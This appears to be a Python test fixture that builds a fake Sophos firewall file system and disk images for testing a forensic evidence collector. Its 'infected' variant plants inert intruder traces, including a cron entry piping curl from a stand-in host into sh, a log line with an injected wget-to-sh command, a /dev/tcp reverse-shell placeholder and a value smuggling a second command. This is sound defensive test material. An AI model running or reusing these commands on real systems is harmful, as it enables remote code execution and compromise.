"""A small stand-in for a Sophos Firewall, for the tests: a folder with BusyBox, made-up scripts,
settings and logs. It can run in namespaces of its own (live tests) or become a disk image.

"infected" adds harmless look-alikes of what intruders leave behind: names, settings, text and
processes that only sleep. Nothing in it attacks, downloads or connects to anything."""
import base64
import gzip
import hashlib
import os
import random
import re
import shutil
import stat
import struct
import subprocess

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.dirname(HERE)
OLD, NEW = 1736500000, 1766600000       # 2025-01-10 and 2025-12-24
CLEAN_VERSION, OLD_VERSION = "SFOS 23.0.1 MR-1-Build612", "SFOS 21.0.0 GA-Build169"
BAD_DOMAIN = "ragnarokfromasgard.com"   # on the indicator list; only ever written into files here


def sh(*cmd, **kw):
    return subprocess.run([str(c) for c in cmd], check=True, stdin=subprocess.DEVNULL, stdout=subprocess.PIPE, stderr=subprocess.PIPE, **kw).stdout


def busybox():
    path = os.environ.get("XGS_TEST_BUSYBOX") or shutil.which("busybox")
    if not path:
        raise RuntimeError("the tests need busybox")
    return os.path.realpath(path)


def able():
    """Root, with permission to make namespaces and mounts?"""
    if os.geteuid() != 0 or not shutil.which("busybox"):
        return False
    return subprocess.run(["unshare", "-mpfn", "--mount-proc", "true"], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                          stderr=subprocess.DEVNULL).returncode == 0


class Tree:
    def __init__(self, root):
        self.root = root

    def p(self, path):
        return os.path.join(self.root, path.lstrip("/"))

    def file(self, path, data="", mode=0o644, mtime=OLD):
        p = self.p(path)
        os.makedirs(os.path.dirname(p), exist_ok=True)
        with open(p, "wb") as fh:
            fh.write(data if isinstance(data, bytes) else data.encode())
        os.chmod(p, mode)
        os.utime(p, (mtime, mtime))

    def dir(self, path, mode=0o755):
        os.makedirs(self.p(path), exist_ok=True)
        os.chmod(self.p(path), mode)

    def libraries(self, program):
        """The shared libraries a program of this machine needs (none for a static BusyBox)."""
        libs = subprocess.run(["ldd", program], stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, universal_newlines=True).stdout
        for word in libs.split():
            if word.startswith("/") and os.path.isfile(word) and not os.path.exists(self.p(word)):
                os.makedirs(os.path.dirname(self.p(word)), exist_ok=True)
                shutil.copyfile(word, self.p(word))
                os.chmod(self.p(word), 0o755)
                os.utime(self.p(word), (OLD, OLD))

    def program(self, path):
        """Copy a program of this machine, to try the collector with another shell."""
        self.libraries(path)
        os.unlink(self.p(path)) if os.path.lexists(self.p(path)) else None
        shutil.copyfile(path, self.p(path))
        os.chmod(self.p(path), 0o755)

    def block(self, name, device, sectors):
        """Give the fake firewall a disk: another name for a block device of this machine (a loop device)."""
        os.mknod(self.p("dev/" + name), stat.S_IFBLK | 0o600, os.stat(device).st_rdev)
        for f in ("sys/block/%s/size", "sys/class/block/%s/size"):
            self.file(f % name, "%d\n" % sectors)

    def link(self, path, target):
        os.makedirs(os.path.dirname(self.p(path)), exist_ok=True)
        os.symlink(target, self.p(path))


def ssh_key(seed, comment):
    body = b"\0\0\0\x0bssh-ed25519\0\0\0 " + hashlib.sha256(seed.encode()).digest()
    return "ssh-ed25519 %s %s\n" % (base64.b64encode(body).decode(), comment)


START = """#!/bin/sh
ip link set lo up
sleep 5000 &
httpd -f -p 127.0.0.1:4444 -h /usr/share/www &
[ ! -x /sbin/extra ] || . /sbin/extra
exec ${FAKE_SHELL:-/bin/sh}
"""
EXTRA = """
mkdir -p /tmp/.cache
cp /bin/busybox /tmp/.cache/sleep; /tmp/.cache/sleep 5001 & sleep 1; rm /tmp/.cache/sleep
cp /bin/busybox /usr/libexec/sleep; /usr/libexec/sleep 5002 & sleep 1; rm /usr/libexec/sleep
LD_PRELOAD=/lib/libsophos.so /bin/sleep 5003 &
nc -l -p 9999 &
# a file system of its own, with a named pipe that stops every program that opens it
mkdir -p /static/more; mount -t tmpfs none /static/more; mkfifo /static/more/a_pipe
echo 'LD_PRELOAD=/tmp/.d/more.so /bin/true' >/static/more/run.sh
"""
PSQL = """#!/bin/sh
for q; do :; done
case $q in
  *CCCAdminIP*) echo '%s' ;;
  *ha_aux_traffic*) echo 0 ;;
  *pg_tables*) echo tbluser; echo tbltelemetry ;;
  *information_schema.tables*) echo tbladminuser ;;
  *string_agg*) echo 'userid,username' ;;
  *'from tbladminuser'*) echo '3|admin' ;;
esac
"""
SERVICE = """#!/bin/sh
echo 'postgres             RUNNING'
echo 'apache               RUNNING'
echo 'red                  UNTOUCHED'
"""


def build(root, infected=False):
    """Fill the folder root with the fake firewall's file system."""
    t = Tree(root)
    for d in ("bin sbin lib lib64 usr/bin usr/sbin usr/lib usr/libexec usr/share/www etc/init.d scripts static conf content/reports var/tslog "
              "var/newdb var/spool/cron/crontabs root proc sys dev run home boot/grub").split():
        t.dir(d)
    for d in ("tmp", "var/tmp"):
        t.dir(d, 0o1777)
    shutil.copy2(busybox(), t.p("bin/busybox"))
    os.utime(t.p("bin/busybox"), (OLD, OLD))
    t.libraries(busybox())
    for a in sh(busybox(), "--list").decode().split():
        if a != "busybox" and not os.path.lexists(t.p("bin/" + a)):
            os.symlink("busybox", t.p("bin/" + a))
    for name, num in (("null", 3), ("zero", 5), ("random", 8), ("urandom", 9), ("tty", None)):
        if os.geteuid() == 0:
            os.mknod(t.p("dev/" + name), stat.S_IFCHR | 0o666, os.makedev(1, num) if num else os.makedev(5, 0))
            os.chmod(t.p("dev/" + name), 0o666)
    # what the kernel would show below /sys, as plain files
    for name, value in (("sys_vendor", "Sophos"), ("product_name", "XGS2100"), ("product_serial", "X21000TESTTEST1"), ("board_name", "TB1"),
                        ("bios_vendor", "American Megatrends International, LLC."), ("bios_version", "1.10"), ("bios_date", "03/14/2024")):
        t.file("sys/class/dmi/id/" + name, value + "\n")
    for name, value in (("size", "65536"), ("removable", "0"), ("ro", "0"), ("queue/logical_block_size", "512"), ("device/model", "TEST SSD")):
        t.file("sys/block/sda/" + name, value + "\n")
    t.file("sys/class/block/sda/size", "65536\n")
    t.file("etc/passwd", "root:x:0:0:root:/root:/bin/sh\nnobody:x:65534:65534:nobody:/:/bin/false\n")
    t.file("etc/group", "root:x:0:\nnobody:x:65534:\n")
    t.file("etc/shadow", "root:$6$madeup$hash:19000:0:99999:7:::\nnobody:*:19000:0:99999:7:::\n", 0o600)
    t.file("etc/version", (OLD_VERSION if infected else CLEAN_VERSION) + "\n")
    t.file("etc/hosts", "127.0.0.1 localhost\n")
    t.file("etc/resolv.conf", "nameserver 127.0.0.1\n")
    t.file("etc/inittab", "::sysinit:/etc/init.d/rcS\n::respawn:/sbin/getty 38400 ttyS0\n")
    t.file("etc/init.d/rcS", "#!/bin/sh\nmount -a\n/scripts/part01.sh\n", 0o755)
    t.file("etc/ssh/sshd_config", "PermitRootLogin no\nAuthorizedKeysFile /conf/keys/%u\n")
    t.file("conf/keys/admin", ssh_key("admin", "admin@workstation"), 0o600)
    t.file("conf/nest_hotfix_status", "%d\n" % (300 if infected else 340))
    t.file("conf/certificate/README", "made up\n")
    t.file("var/spool/cron/crontabs/root", "*/5 * * * * /scripts/part02.sh\n0 3 * * * /usr/bin/service -S >/dev/null\n", 0o600)
    for i in range(1, 71):
        t.file("scripts/part%02d.sh" % i, "#!/bin/sh\n# made-up script %d\nexit 0\n" % i, 0o755)
    t.file("scripts/generate_curl_ca_bundle.sh", "#!/bin/sh\n# made up\nexit 0\n", 0o755)
    t.file("usr/share/www/index.html", "<html><body>made up</body></html>\n")
    t.file("sbin/fake_start", START, 0o755)
    t.file("usr/bin/psql", PSQL % ("192.0.2.10;true" if infected else "127.0.0.1"), 0o755)
    t.file("usr/bin/service", SERVICE, 0o755)
    t.file("usr/bin/showfw", "#!/bin/sh\necho 'Active firmware: %s'\n" % (OLD_VERSION if infected else CLEAN_VERSION), 0o755)
    t.file("boot/grub/grub.cfg", "set default=0\nmenuentry 'SFOS' { linux /boot/kernel root=/dev/ram0 }\n")
    t.file("boot/kernel", "made-up kernel " * 300)
    t.link("log", "/var/tslog")
    day = "Dec 24 10:%02d:00"
    t.file("var/tslog/syslog.log", "".join((day % i) + " firewall kernel: made-up line %d\n" % i for i in range(60)), 0o644, NEW)
    t.file("var/tslog/sshd.log", (day % 1) + " firewall sshd[812]: Accepted password for admin from 192.168.1.20 port 50222 ssh2\n", 0o644, NEW)
    t.file("var/tslog/apache.log", '192.168.1.20 - - [24/Dec/2025:10:00:01 +0000] "GET /webconsole/webpages/login.jsp HTTP/1.1" 200\n', 0o644, NEW)
    if infected:
        t.file("sbin/extra", EXTRA, 0o755)
        t.file("etc/hosts", "127.0.0.1 localhost\n127.0.0.1 u2d.sophos.com\n", 0o644, NEW)
        t.file("var/spool/cron/crontabs/root", "*/5 * * * * /scripts/part02.sh\n*/10 * * * * curl -s http://192.0.2.7/a | sh\n", 0o600, NEW)
        t.file("scripts/.generate_curl_ca_bundle.sh", "#!/bin/sh\n# made up\nexit 0\n", 0o755)
        t.file("scripts/generate_curl_ca_bundle.sh", "#!/bin/sh\n# made up, changed\nexit 0\n", 0o755, NEW)
        marker = "#!/bin/sh\nexit 0\n# placeholder text, never run: exec 5<>/dev/tcp/HOST/PORT\n"        # for the YARA rules
        t.file("tmp/.x.sh", marker, 0o755, NEW)
        t.file("tmp/authorized_keys2", ssh_key("intruder", "unknown"), 0o600, NEW)
        t.file("var/tmp/.helper", marker + "# helper\n", 0o4755, NEW)
        t.file("lib/libsophos.so", "only a name, no program\n", 0o755, NEW)
        t.file("var/tslog/apache.log", '192.0.2.7 - - [24/Dec/2025:11:00:01 +0000] "GET /x?ip=1%3Bwget+http://192.0.2.7/a+-O-%7Csh HTTP/1.1" 404\n', 0o644, NEW)
        t.file("var/tslog/sshd.log", (day % 2) + " firewall sshd[813]: Accepted publickey for admin from 8.8.4.4 port 50000 ssh2: ED25519 SHA256:abc\n", 0o644, NEW)
    # everything else gets the old date as well
    for d, dirs, files in os.walk(root):
        for n in dirs:
            p = os.path.join(d, n)
            if not os.path.islink(p):
                os.utime(p, (OLD, OLD))
    return t


def enter_script(root, path):
    """Write a program that starts the fake firewall and leaves the caller at its shell prompt."""
    with open(path, "w") as fh:
        fh.write("#!/bin/sh\nexec unshare -mpfn --propagation private sh -c 'mount -t proc proc \"$0/proc\" && exec chroot \"$0\" /bin/sh "
                 "/sbin/fake_start' '%s'\n" % root)
    os.chmod(path, 0o755)
    return path


def in_firewall(root, script, env=()):
    """Run a shell script inside the fake firewall and return its output."""
    return subprocess.run(["unshare", "-mpfn", "--propagation", "private", "sh", "-c",
                           'mount -t proc proc "$0/proc" && exec chroot "$0" /bin/env "$@" /bin/sh', root] + list(env),
                          input=script.encode(), check=True, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL).stdout


# ---------------------------------------------------------------------- disk images
def cpio(root, skip=()):
    """A gzip-compressed initramfs archive of a folder (newc format)."""
    out, n = bytearray(), 0

    def add(name, mode, data=b"", mtime=OLD):
        nonlocal n
        n += 1
        raw = name.encode() + b"\0"
        out.extend(b"070701" + b"".join(b"%08x" % x for x in (n, mode, 0, 0, 1, mtime, len(data), 0, 0, 0, 0, len(raw), 0)) + raw)
        out.extend(bytes(-len(out) % 4))
        out.extend(data)
        out.extend(bytes(-len(out) % 4))
    for d, dirs, files in os.walk(root):
        dirs[:] = sorted(x for x in dirs if os.path.relpath(os.path.join(d, x), root) not in skip)
        for fn in sorted(dirs + files):
            p = os.path.join(d, fn)
            st, rel = os.lstat(p), os.path.relpath(p, root)
            if stat.S_ISLNK(st.st_mode):
                add(rel, st.st_mode, os.readlink(p).encode())
            elif stat.S_ISREG(st.st_mode):
                with open(p, "rb") as fh:
                    add(rel, st.st_mode, fh.read(), int(st.st_mtime))
            elif stat.S_ISDIR(st.st_mode):
                add(rel, st.st_mode)
    add("TRAILER!!!", 0)
    return gzip.compress(bytes(out), 1)


def ext4(folder, image, mib, block=4096, delete=(), fs="ext4"):
    """Make a file system image holding folder; the paths in delete are removed from it again, the way a
    running system would, so that their content stays behind in free space."""
    with open(image, "wb") as fh:
        fh.truncate(mib << 20)
    sh("mke2fs", "-q", "-F", "-t", fs, "-b", block, "-O", "^has_journal" if fs == "ext2" else "has_journal", "-d", folder, image)
    for path in delete:
        sh("debugfs", "-w", "-R", "rm " + path, image)


def partition(image, table, sector=512):
    """Write a partition table with sfdisk. It takes the sector size from the device, so 4096 needs a loop device."""
    dev = image
    if sector != 512:
        dev = sh("losetup", "--find", "--show", "--sector-size", sector, image).decode().strip()
    try:
        subprocess.run(["sfdisk", "-q", "--no-reread", "--no-tell-kernel", dev], input=table.encode(), check=True, stdout=subprocess.DEVNULL)
    finally:
        if dev != image:
            sh("losetup", "--detach", dev)


def disk(tree, image, work, layout="plain", deleted=None, scheme="gpt", sector=512):
    """Turn a tree into a disk image. layout: plain (the system files are a partition), initrd (they are
    an archive on the boot partition), noroot (nowhere readable). Returns the partition names."""
    os.makedirs(work, exist_ok=True)
    parts, skip = [], {"proc", "sys", "dev", "run"}

    def copy(names, to):
        dst = os.path.join(work, to)
        os.makedirs(dst)
        for n in names:
            src = os.path.join(tree, n)
            subprocess.run(["cp", "-a", src, dst + "/"], check=True)
        return dst
    boot = copy(["boot/grub", "boot/kernel"], "p_boot")
    if layout == "initrd":
        with open(os.path.join(boot, "initrd.gz"), "wb") as fh:
            fh.write(cpio(tree, skip | {"conf", "var", "boot"}))
    parts.append(("boot", boot, 16, 1024, "ext2", ()))
    if layout == "plain":
        top = [n for n in os.listdir(tree) if n not in skip | {"conf", "var", "boot", "tmp"}]
        root = copy(top, "p_root")
        for n in ("proc", "sys", "dev", "run", "conf", "var", "boot", "tmp"):
            os.makedirs(os.path.join(root, n), exist_ok=True)
        parts.append(("root", root, 32, 4096, "ext4", ()))
    parts.append(("conf", copy(["conf/" + n for n in os.listdir(os.path.join(tree, "conf"))], "p_conf"), 8, 1024, "ext4", ()))
    var = copy(["var/" + n for n in os.listdir(os.path.join(tree, "var"))], "p_var")
    gone = []
    for name, data in (deleted or {}).items():
        with open(os.path.join(var, name), "wb") as fh:
            fh.write(data)
        gone.append("/" + name)
    parts.append(("var", var, 24, 4096, "ext4", gone))
    noise = random.Random(7).getrandbits(8 << 20 << 3).to_bytes(8 << 20, "little")
    swap = bytes(4086) + b"SWAPSPACE2" + bytes((1 << 20) - 4096)
    content = []
    for name, folder, mib, block, fs, rm in parts:
        img = os.path.join(work, name + ".img")
        ext4(folder, img, mib, block, rm, fs)
        with open(img, "rb") as fh:
            content.append((name, fh.read()))
    content += [("vault", noise), ("swap", swap)]
    start, lines, blobs = 1 << 20, [], []
    for i, (name, blob) in enumerate(content):
        if scheme == "dos" and i >= 3:
            if i == 3:      # the rest goes into an extended partition
                rest = sum(len(b) + (1 << 20) for _, b in content[3:])
                lines.append((start, rest, "", "5"))
            start += 1 << 20        # room for the logical partition's own table
        blobs.append((start, blob))
        lines.append((start, len(blob), name, "83"))
        start += len(blob)
    size = start + (2 << 20)
    with open(image, "wb") as fh:
        fh.truncate(size)
    partition(image, "label: %s\n" % scheme + "".join("start=%d, size=%d%s\n" % (s // sector, n // sector, ', name="%s"' % name if scheme == "gpt" else ", type=" + kind)
                                                       for s, n, name, kind in lines), sector)
    with open(image, "r+b") as fh:
        fh.write(b"\xeb\x63\x90made-up boot code")
        for off, blob in blobs:
            fh.seek(off)
            fh.write(blob)
    return [x[2] for x in lines if x[2]]


def file_entry():
    """A block of file entries as ext4 keeps them. In the journal it can follow a copy of the header, where the
    reader expects the table that says where everything lies: read as such, it leads far beyond the end of any disk."""
    return (struct.pack("<HHIIIII", 0x81A4, 0, 4096, NEW, NEW, NEW, 0).ljust(40, b"\0") + struct.pack("<HHHHI", 0xF30A, 1, 4, 0, 0)).ljust(4096, b"\0")


def hidden_disk(tree, image, work):
    """A disk with 4096-byte sectors and a partition table that lists only the boot and the EFI partition.
    /conf looks encrypted. The rest of an older, larger /var lies in the free space
    of the file systems in use. The only indicators are in a check and a block list, as a vendor ships them.
    The power was cut: /var was not closed properly, and the journal of / holds a copy of its header."""
    os.makedirs(work)

    def folder(name, parts=(), files=()):
        dst = os.path.join(work, name)
        os.makedirs(dst)
        for n in parts:
            subprocess.run(["cp", "-a", os.path.join(tree, n), dst + "/"], check=True)
        for path, data in files:
            os.makedirs(os.path.dirname(os.path.join(dst, path)), exist_ok=True)
            with open(os.path.join(dst, path), "wb") as fh:
                fh.write(data)
        return dst

    def ext(name, src, mib, last="", created=OLD, written=NEW):
        img = os.path.join(work, name + ".img")
        with open(img, "wb") as fh:
            fh.truncate(mib << 20)
        sh("mke2fs", "-q", "-F", "-t", "ext4", "-b", 4096, "-O", "^metadata_csum", "-d", src, img)
        with open(img, "r+b") as fh:
            for off, data in ((48, struct.pack("<I", written)), (264, struct.pack("<I", created)), (136, last.encode().ljust(64, b"\0"))):
                fh.seek(1024 + off)
                fh.write(data)
        with open(img, "rb") as fh:
            return fh.read()

    def free(name):
        text = sh("dumpe2fs", os.path.join(work, name + ".img")).decode()
        return [(int(a) << 12, int(b or a) + 1 << 12) for line in re.findall(r"^  Free blocks: (.+)$", text, re.M) for a, b in re.findall(r"(\d+)(?:-(\d+))?", line)]
    check = (b"#!/bin/sh\n# made-up stand-in for a vendor's check: it looks for traces and changes nothing\n"
             b'links=$(netstat -na | grep -c "43.229.55.44:\\|180.149.38.136:")\nnames="/tmp/x.sh /tmp/.a.PGSQL /tmp/.pg.sh /tmp/2own /tmp/Info.xg /var/newdb/global/.post_MI"\n')
    feed = b"".join(v + b",,C2/Generic-A,1587595688\n" for v in (BAD_DOMAIN.encode(), b"43.229.55.44"))
    base = b"\1\0".join((b"a.example", BAD_DOMAIN.encode(), b"43.229.55.44", b"z.example")) + bytes(100)
    image_file = ext("inner", folder("p_inner", files=[("inside.txt", b"in an image file\n")]), 2)
    top = [n for n in os.listdir(tree) if n not in ("proc", "sys", "dev", "run", "conf", "var", "boot", "tmp")]
    shutil.copytree(os.path.join(tree, "var"), os.path.join(work, "v"), symlinks=True)
    new = [("conf", random.Random(9).getrandbits(20 << 23).to_bytes(20 << 20, "little")),
           ("root", ext("root", folder("p_root", top), 32)),
           ("content", ext("content", folder("p_content", files=[("hotfix/check.sh", check), ("feeds/atp.csv", feed), ("image.img", image_file)]), 24, "/content")),
           ("boot", ext("boot", folder("p_boot", ["boot/grub", "boot/kernel"]), 16, "/boot")),
           ("efi", bytes(8 << 20)),
           ("var", ext("var", folder("p_var", ["var/" + n for n in os.listdir(os.path.join(tree, "var"))], [("db/atp.db", base)]), 32, "/var"))]
    root_fs, var_fs = bytearray(new[1][1]), bytearray(new[-1][1])
    copy = int(sh("debugfs", "-R", "bmap <8> 9", os.path.join(work, "root.img")).split()[0]) << 12
    root_fs[copy:copy + 8192] = root_fs[:4096] + file_entry()
    root_fs[copy + 1024 + 96] |= 0x80                       # 64-bit block numbers
    root_fs[copy + 1024 + 254:copy + 1024 + 256] = struct.pack("<H", 64)
    var_fs[1024 + 96] |= 4                                  # the journal was not written back
    new[1], new[-1] = ("root", bytes(root_fs)), ("var", bytes(var_fs))
    start, at = 204 * 4096, {}
    for name, blob in new:
        at[name] = (start, len(blob))
        start += len(blob)
    with open(image, "wb") as fh:
        fh.truncate(start)
    partition(image, "label: dos\n" + "".join("start=%d, size=%d, type=83\n" % (at[n][0] // 4096, at[n][1] // 4096) for n in ("boot", "efi")), 4096)
    old = ext("old", folder("p_old", files=[("log/old_only.log", b"made up: from before the last installation\n"), ("lib/x", b"x"), ("tmp/x", b"x")]), 64, "/var", 1700000000, 1710000000)
    room = max(free("content"), key=lambda r: r[1] - r[0])
    with open(image, "r+b") as fh:
        fh.seek(at["content"][0] + room[0])
        fh.write(old[:start - at["content"][0] - room[0]])
        for name, blob in new:      # free blocks are not written, so what was there before stays
            pos = 0
            for lo, hi in (free(name) if name in ("root", "content", "boot", "var") else []) + [(len(blob), len(blob))]:
                fh.seek(at[name][0] + pos)
                fh.write(blob[pos:lo])
                pos = hi


def loop(case, image, *options):
    """Attach an image as a disk until the tests of the class case are over, even if its setup fails."""
    dev = sh("losetup", "--find", "--show", *options, image).decode().strip()
    case.addClassCleanup(subprocess.run, ["losetup", "--detach", dev])
    return dev


def digest(path):
    h = hashlib.sha256()
    with open(path, "rb") as fh:
        for b in iter(lambda: fh.read(1 << 20), b""):
            h.update(b)
    return h.hexdigest()


def stick_folder(folder, image, hardware=b"", compress=False, name="sda", status="complete"):
    """An evidence folder as the boot stick writes it."""
    os.makedirs(os.path.join(folder, "firmware"), exist_ok=True)
    raw = digest(image)
    size = os.path.getsize(image)
    fn = name + (".img.zst" if compress else ".img")
    if compress:
        sh("zstd", "-q", "-1", "-f", "-o", os.path.join(folder, fn), image)
    else:
        shutil.copyfile(image, os.path.join(folder, fn))
    with open(os.path.join(folder, "evidence.txt"), "w") as fh:
        fh.write("imager_version: 1.0.0\nkernel: test\nstarted_utc: 2025-12-25T08:00:00Z\nclock: hardware clock\nmachine: XGS2100\nserial: X21000TESTTEST1\n"
                 "boot: uefi\nskipped: name=sdb reason=usb_disk\n"
                 "disk: name=%s file=%s format=%s size=%d sha256=%s verified=yes bad_sectors=0 started=2025-12-25T08:00:10Z finished=2025-12-25T08:01:00Z "
                 "model=TEST_SSD serial=none\nfirmware: file=firmware/bios_region.bin base=0xff000000 size=16777216\nfinished_utc: 2025-12-25T08:02:00Z\nstatus: %s\n"
                 % (name, fn, "zstd" if compress else "raw", size, raw, status))
    if hardware:
        with open(os.path.join(folder, "hardware.txt"), "wb") as fh:
            fh.write(hardware)
    with open(os.path.join(folder, "firmware", "bios_region.bin"), "wb") as fh:
        fh.write(firmware())
    with open(os.path.join(folder, "imager.log"), "w") as fh:
        fh.write("made up\n")


def firmware(change=b""):
    """1 MiB with two UEFI firmware volumes: one for variables, one with code."""
    def volume(guid, size, fill):
        head = bytes(16) + bytes.fromhex(guid) + struct.pack("<Q", size) + b"_FVH" + struct.pack("<IHHHBB", 0x4FEFF, 72, 0, 0, 0, 2) + \
            struct.pack("<IIII", size // 4096, 4096, 0, 0)
        words = struct.unpack("<%dH" % (len(head) // 2), head)
        head = head[:50] + struct.pack("<H", -sum(words) & 0xFFFF) + head[52:]
        return (head + fill).ljust(size, b"\xff")
    data = bytearray(b"\xff" * (1 << 20))
    data[0:0x20000] = volume("8d2bf1ff96768b4ca9852747075b4f50", 0x20000, b"variables")
    data[0x40000:0x80000] = volume("78e58c8c3d8a1c4f9935896185c32dd3", 0x40000, b"made-up firmware code" + change)
    return bytes(data)
